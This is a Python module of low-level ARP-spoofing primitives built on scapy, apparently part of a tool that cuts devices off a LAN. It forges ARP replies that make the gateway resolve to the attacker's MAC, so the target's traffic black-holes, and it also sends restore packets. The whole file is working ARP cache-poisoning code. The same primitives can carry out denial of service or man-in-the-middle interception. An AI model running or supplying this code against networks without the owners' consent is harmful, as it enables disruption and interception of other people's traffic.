"""Low-level ARP-spoof primitives (IPv4).

To cut a target's route off the LAN we poison the target's ARP cache so the
gateway IP resolves to *our* MAC, then simply do not forward its traffic — the
packets black-hole. Restoring sends the correct gateway MAC back to the target.

IPv6 / NDP is not spoofed in v1; a dual-stack client may retain IPv6
connectivity. Blocks are held only while this process runs: if the container
stops, every poisoned cache ages out and access returns.
"""
from __future__ import annotations

import logging

log = logging.getLogger(__name__)


def get_if_mac(iface: str) -> str:
    from scapy.all import get_if_hwaddr  # type: ignore
    return get_if_hwaddr(iface).lower()


def resolve_mac(ip: str, iface: str, timeout: float = 2.0) -> str | None:
    """ARP-resolve an IP to a MAC on the given interface."""
    from scapy.all import getmacbyip  # type: ignore
    try:
        mac = getmacbyip(ip)
        return mac.lower() if mac else None
    except Exception as e:
        log.debug("resolve_mac(%s) failed: %s", ip, e)
        return None


def send_spoof(target_ip: str, target_mac: str, gateway_ip: str,
               our_mac: str, iface: str):
    """Tell the target that gateway_ip is-at our_mac (poison)."""
    from scapy.all import ARP, Ether, sendp  # type: ignore
    pkt = Ether(dst=target_mac, src=our_mac) / ARP(
        op=2, psrc=gateway_ip, hwsrc=our_mac, pdst=target_ip, hwdst=target_mac
    )
    sendp(pkt, iface=iface, verbose=0)


def send_restore(target_ip: str, target_mac: str, gateway_ip: str,
                 gateway_mac: str, iface: str, count: int = 5):
    """Heal the target's ARP cache: gateway_ip is-at the real gateway_mac."""
    from scapy.all import ARP, Ether, sendp  # type: ignore
    pkt = Ether(dst=target_mac, src=gateway_mac) / ARP(
        op=2, psrc=gateway_ip, hwsrc=gateway_mac, pdst=target_ip, hwdst=target_mac
    )
    sendp(pkt, iface=iface, count=count, inter=0.2, verbose=0)
